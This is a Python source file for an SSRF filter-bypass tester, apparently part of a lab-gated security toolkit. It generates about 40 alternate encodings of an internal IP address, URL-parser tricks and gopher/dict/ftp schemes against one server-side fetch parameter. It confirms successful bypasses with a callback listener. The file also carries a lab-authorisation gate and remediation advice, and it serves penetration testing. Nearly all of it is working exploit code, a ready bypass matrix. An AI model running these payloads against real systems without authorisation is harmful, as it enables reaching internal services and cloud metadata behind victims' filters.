"""[EXPLOIT: lab-only] ssrf-filter-matrix — does the address filter in front
of ONE server-side fetch parameter hold? (CWE-918)

Gate (core/lab_gate.py, before the first request): env LAB=1; a
non-loopback target also needs LAB_REMOTE_ACK=<written authorisation>.

Niche vs existing code: ssrf_metadata_lab proves the cloud metadata step,
exploit_playbooks `ssrf-chain` proves one plain SSRF. This skill tests the
FILTER: about 40 spellings of the same internal address (decimal, octal,
hex, short, IPv6, mapped, Unicode digits, encoded), URL parser tricks
(userinfo, fragment, backslash, missing slashes), other schemes (gopher,
dict, ftp), and optionally an own redirector and an own rebinding name.

Proof, not guesswork:
  - default: the skill opens its own listener on 127.0.0.1 and asks the
    target to reach it. A variant counts only when the listener receives
    that variant's one-time token, twice. An endpoint that merely echoes
    the URL never reaches the listener, so it cannot produce a claim.
  - --internal-url URL --marker TEXT: for a page only the target can
    reach. A variant counts when TEXT is in the response, twice, and not
    in the control response. TEXT must not be part of the URL.
  - remote target: --listen 0.0.0.0:8000 --callback http://my.host:8000

Order: control, the plain internal URL, then the variants. When the plain
URL already works there is no filter, and the matrix is skipped.
When nothing arrives, the result says whether the endpoint was ever seen
fetching at all; "never seen fetching" is not the same as "safe".

Exit: 0 report written; 2 refused / input error.
"""
from __future__ import annotations

import argparse
import ipaddress
import json
import re
import secrets
import socket
import sys
import threading
import time
import urllib.parse
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "core"))
from findings import make_finding, write_findings  # noqa: E402
from http_probe import BudgetExceeded, Probe  # noqa: E402
import lab_gate  # noqa: E402

TOOL = "ssrf-filter-matrix"
SCHEMA = "secai.ssrf-filter-matrix/1"
BUDGET = 70


class Listener:
    """Tiny TCP listener: records what arrives, answers HTTP or a banner."""

    def __init__(self, host: str = "127.0.0.1", port: int = 0):
        self.content = "secai-" + secrets.token_hex(12)  # never sent to the target
        self.hits: list[str] = []
        self.socks = [self._bind(socket.AF_INET, host, port)]
        self.port = self.socks[0].getsockname()[1]
        if host == "127.0.0.1":
            try:
                self.socks.append(self._bind(socket.AF_INET6, "::1", self.port))
            except OSError:
                pass  # no IPv6 loopback here: IPv6 variants simply cannot hit
        for s in self.socks:
            threading.Thread(target=self._serve, args=(s,), daemon=True).start()

    @staticmethod
    def _bind(family, host, port):
        s = socket.socket(family, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((host, port))
        s.listen(16)
        return s

    def _serve(self, s):
        while True:
            try:
                c, _ = s.accept()
            except OSError:
                return
            threading.Thread(target=self._one, args=(c,), daemon=True).start()

    def _one(self, c):
        with c:
            c.settimeout(0.7)
            data = b""
            try:
                data = c.recv(4096)
            except OSError:
                try:  # the client waits for a banner (ftp, smtp)
                    c.sendall(b"220 secai\r\n")
                    data = c.recv(4096) or b"(banner protocol)"
                except OSError:
                    data = b"(connection without data)"
            self.hits.append(data.decode("latin-1"))
            body = self.content.encode()
            try:
                c.sendall(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: "
                          + str(len(body)).encode() + b"\r\nConnection: close\r\n\r\n" + body)
            except OSError:
                pass

    def saw(self, token: str, wait: float) -> "str | None":
        end = time.monotonic() + wait
        while True:
            for h in self.hits:
                if token in h:
                    return h
            if time.monotonic() >= end:
                return None
            time.sleep(0.03)

    def close(self):
        for s in self.socks:
            s.close()


def _digits(text: str, table: str) -> str:
    return "".join(table[int(c)] if c.isdigit() else c for c in text)


def host_forms(ip: str) -> list[tuple[str, str]]:
    """Other spellings of one IPv4 address."""
    a = ipaddress.IPv4Address(ip)
    n, o = int(a), [int(x) for x in ip.split(".")]
    hx = f"{n:08x}"
    enc = "".join(f"%{ord(c):02X}" for c in ip)
    out = [
        ("decimal", str(n)), ("hex", f"0x{hx}"), ("octal", f"0{n:o}"),
        ("hex-dotted", ".".join(f"0x{x:x}" for x in o)),
        ("octal-dotted", ".".join(f"0{x:o}" for x in o)),
        ("mixed", f"0x{o[0]:x}.{o[1]}.{o[2] * 256 + o[3]}"),
        ("short3", f"{o[0]}.{o[1]}.{o[2] * 256 + o[3]}"),
        ("short", f"{o[0]}.{o[1] * 65536 + o[2] * 256 + o[3]}"),
        ("trailing-dot", ip + "."),
        ("ipv4-mapped", f"[::ffff:{ip}]"), ("ipv4-mapped-hex", f"[::ffff:{hx[:4]}:{hx[4:]}]"),
        ("ipv4-mapped-long", f"[0:0:0:0:0:ffff:{ip}]"),
        ("encoded-host", enc), ("double-encoded-host", enc.replace("%", "%25")),
        ("fullwidth-digits", _digits(ip, "０１２３４５６７８９")),
        ("enclosed-digits", _digits(ip, "⓪①②③④⑤⑥⑦⑧⑨")),
        ("ideographic-dot", ip.replace(".", "。")),
    ]
    if a.is_loopback:
        out += [("name", "localhost"), ("name-case", "LocalHost"), ("name-dot", "localhost."),
                ("zero", "0.0.0.0"), ("zero-short", "0"), ("ipv6-loopback", "[::1]"),
                ("ipv6-any", "[::]"), ("ipv6-zone", "[::1%25lo]")]
    return out


def variants(url: str, allowed: str = "example.com") -> list[tuple[str, str]]:
    """All spellings of one http URL whose host is an IPv4 address."""
    p = urllib.parse.urlsplit(url)
    host, port = p.hostname or "", f":{p.port}" if p.port else ""
    path = (p.path or "/") + (f"?{p.query}" if p.query else "")
    hp = host + port
    out = [(n, f"{p.scheme}://{h}{port}{path}") for n, h in host_forms(host)]
    out += [
        ("userinfo", f"{p.scheme}://{allowed}@{hp}{path}"),
        ("userinfo-port", f"{p.scheme}://{allowed}:80@{hp}{path}"),
        ("userinfo-backslash", f"{p.scheme}://{allowed}\\@{hp}{path}"),
        ("fragment", f"{p.scheme}://{hp}{path}#@{allowed}/"),
        ("backslash", f"{p.scheme}://{hp}\\@{allowed}{path}"),
        ("semicolon", f"{p.scheme}://{hp};{allowed}{path}"),
        ("allowed-in-query", f"{p.scheme}://{hp}{path}{'&' if p.query else '?'}{allowed}"),
        ("scheme-case", f"hTtP://{hp}{path}"), ("one-slash", f"{p.scheme}:/{hp}{path}"),
        ("no-slash", f"{p.scheme}:{hp}{path}"), ("three-slashes", f"{p.scheme}:///{hp}{path}"),
        ("scheme-relative", f"//{hp}{path}"), ("leading-space", f" {p.scheme}://{hp}{path}"),
        ("tab-in-scheme", f"ht\ttp://{hp}{path}"),
        ("gopher", f"gopher://{hp}/_{path.lstrip('/')}"),
        ("dict", f"dict://{hp}{path}"), ("ftp", f"ftp://{hp}{path}"),
    ]
    seen, uniq = {url}, []
    for name, u in out:
        if u not in seen:
            seen.add(u)
            uniq.append((name, u))
    return uniq


class Endpoint:
    """The one parameter under test."""

    def __init__(self, url: str, param: str, where: str, probe: Probe):
        self.url, self.param, self.where, self.probe = url, param, where, probe

    def send(self, value: str) -> dict:
        if self.where == "json":
            return self.probe.send(self.url, "POST", {"Content-Type": "application/json"},
                                   json.dumps({self.param: value}).encode())
        if self.where == "form":
            return self.probe.send(self.url, "POST",
                                   {"Content-Type": "application/x-www-form-urlencoded"},
                                   urllib.parse.urlencode({self.param: value}).encode())
        p = urllib.parse.urlsplit(self.url)
        q = [(k, v) for k, v in urllib.parse.parse_qsl(p.query, keep_blank_values=True)
             if k != self.param] + [(self.param, value)]
        return self.probe.send(urllib.parse.urlunsplit(p._replace(query=urllib.parse.urlencode(q))))


def audit(url: str, param: str, obs: dict) -> tuple[list[dict], dict]:
    """Pure: {direct: hit|None, hits: [hit], tried: int, reachable: bool,
    internal: str} -> (rows, meta); hit = {name, payload, full, response, request}."""
    direct, hits = obs["direct"], obs["hits"]
    meta = {"url": url, "param": param, "schema": SCHEMA, "internal": obs["internal"],
            "direct_reached": bool(direct), "bypasses": [h["name"] for h in hits],
            "variants_tried": obs["tried"], "target_answered": obs["reachable"]}
    common = {"tool": TOOL, "target_url": url, "param": param, "lab_only": True}
    fix = ("Resolve the host once, check the resolved address against private, loopback and "
           "link-local ranges, connect to that same address, allow only http and https, and "
           "repeat the check after every redirect. Prefer an allowlist of destinations.")
    if direct or hits:
        h = direct or hits[0]
        kind = "content returned to the caller" if h["full"] else "blind (request made, content not returned)"
        what = ("There is no filter: the plain internal URL is fetched." if direct else
                f"The plain internal URL is blocked, but {len(hits)} other spelling(s) of the same "
                f"address get through: {', '.join(x['name'] for x in hits)}.")
        rows = [make_finding(
            **common, title=f"SSRF {'without a filter' if direct else 'filter bypass'} via '{param}' on {url}",
            severity="high" if h["full"] else "medium", cwe="CWE-918",
            description=f"{what} Seen twice with one-time proof; {kind}. Payload: {h['payload']}",
            recommendation=fix, request=h["request"], response=h["response"][:300],
            poc="\n".join(f"{x['name']}: {x['payload']}" for x in ([direct] if direct else hits)),
            evidence_kind="oob", status="confirmed", verdict=3, confidence=1.0,
            extra={"category": "PROVEN", "safety_class": "active-probe", "bypasses": meta["bypasses"]})]
        return rows, meta
    why = ("The target never answered; nothing can be said." if not obs["reachable"] else
           "The plain URL and every variant stayed away from the internal address. The endpoint was "
           "never seen fetching anything in this run, so this is an observation, not proof of a sound filter.")
    rows = [make_finding(
        **common, title=f"No internal fetch observed via '{param}' on {url}", severity="info",
        description=why, evidence_kind="request-response", finding_class="posture",
        status="confirmed" if obs["reachable"] else "unconfirmed", verdict=0, confidence=1.0,
        extra={"category": "CLEAR" if obs["reachable"] else "MISC"})]
    return rows, meta


def probe_all(ep: Endpoint, internal: str, allowed: str, marker: str,
              listener: "Listener | None", wait: float, extra_urls: list[tuple[str, str]]) -> dict:
    """Drives the requests; returns the observation dict for audit()."""
    control = ep.send("http://127.0.0.1:1/" + secrets.token_hex(6))
    obs = {"direct": None, "hits": [], "tried": 0, "reachable": control["status"] is not None,
           "internal": internal}

    def attempt(name: str, make) -> "dict | None":
        for _ in range(2):  # proven only when it works twice
            token = "s" + secrets.token_hex(8)
            payload = make(token)
            r = ep.send(payload)
            if listener:
                seen, full = listener.saw(token, wait), listener.content in r["body"]
                if seen is None and not full:
                    return None
            else:
                full = marker in r["body"] and marker not in control["body"]
                if not full:
                    return None
        return {"name": name, "payload": payload, "full": full, "request": r["request"],
                "response": r["body"] if full else f"HTTP {r['status']}"}

    def with_token(u: str, t: str) -> str:
        return u.replace("TOKEN", t)

    try:
        obs["direct"] = attempt("direct", lambda t: with_token(internal, t))
        if obs["direct"]:
            return obs
        for name, u in [*variants(internal, allowed), *extra_urls]:
            obs["tried"] += 1
            hit = attempt(name, lambda t, u=u: with_token(u, t))
            if hit:
                obs["hits"].append(hit)
    except BudgetExceeded:
        pass
    return obs


def main(argv: "list[str] | None" = None) -> int:
    ap = argparse.ArgumentParser(
        description="[EXPLOIT: lab-only] ssrf-filter-matrix: address and parser variants against "
                    "one server-side fetch parameter. Requires env LAB=1.")
    ap.add_argument("--url", required=True, help="endpoint that fetches a URL server-side")
    ap.add_argument("--param", default="url", help="parameter that carries the URL (default: url)")
    ap.add_argument("--as", dest="where", choices=["query", "form", "json"], default="query")
    ap.add_argument("--allowed-host", default="example.com",
                    help="a host the filter allows, used in the parser variants")
    ap.add_argument("--internal-url", help="page only the target can reach (needs --marker)")
    ap.add_argument("--marker", default="", help="text on that page; must not be part of the URL")
    ap.add_argument("--listen", help="HOST:PORT for the own listener (remote targets)")
    ap.add_argument("--callback", help="public base URL of that listener")
    ap.add_argument("--redirector", help="own URL that redirects to {target}")
    ap.add_argument("--rebind-host", help="own DNS name that alternates between addresses")
    ap.add_argument("--wait", type=float, default=0.25, help="seconds to wait for a callback")
    ap.add_argument("--out", default="ssrf_filter_matrix.json")
    args = ap.parse_args(argv)
    refused, gate = lab_gate.check(args.url, TOOL)
    if refused is not None:
        return refused

    def bad(msg: str) -> int:
        print(f"[{TOOL}] input error: {msg}", file=sys.stderr)
        return 2
    if not args.param.strip():
        return bad("--param is empty")
    listener = None
    if args.internal_url:
        if not args.marker or args.marker in args.internal_url:
            return bad("--internal-url needs a --marker that is not part of the URL")
        try:
            ipaddress.IPv4Address(urllib.parse.urlsplit(args.internal_url).hostname or "")
        except ValueError:
            return bad("--internal-url must use an IPv4 address")
        internal = args.internal_url
    else:
        if bool(args.listen) != bool(args.callback):
            return bad("--listen and --callback belong together")
        if not args.listen and gate["lab_gate"] != "loopback":
            return bad("a remote target needs --listen/--callback or --internal-url/--marker")
        m = re.fullmatch(r"([\d.]+):(\d+)", args.listen or "127.0.0.1:0")
        if not m:
            return bad("--listen must be IPv4:PORT")
        try:
            listener = Listener(m.group(1), int(m.group(2)))
        except OSError as exc:
            return bad(f"cannot listen: {exc}")
        internal = (args.callback.rstrip("/") if args.callback
                    else f"http://127.0.0.1:{listener.port}") + "/TOKEN"
    extra = []
    if args.redirector:
        extra.append(("redirect", args.redirector.replace("{target}", urllib.parse.quote(internal, safe=""))))
    if args.rebind_host:
        p = urllib.parse.urlsplit(internal)
        extra += [(f"rebinding-{i}", f"http://{args.rebind_host}:{p.port or 80}{p.path}?r={i}")
                  for i in range(1, 6)]
    probe = Probe(BUDGET, user_agent="secai-ssrf-lab")
    ep = Endpoint(args.url, args.param, args.where, probe)
    host = urllib.parse.urlsplit(internal).hostname or ""
    try:
        ipaddress.IPv4Address(host)
        obs = probe_all(ep, internal, args.allowed_host, args.marker, listener, args.wait, extra)
    except ValueError:
        return bad("--callback must use an IPv4 address")
    finally:
        if listener:
            listener.close()
    rows, meta = audit(args.url, args.param, obs)
    meta.update(gate)
    meta.update({"requests": probe.sent, "safety_class": "active-probe", "tier": "exploit-lab",
                 "lab_only": True})
    write_findings(args.out, rows, meta)
    print(f"{TOOL}: direct={meta['direct_reached']} bypasses={len(meta['bypasses'])} "
          f"({probe.sent} requests) -> {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
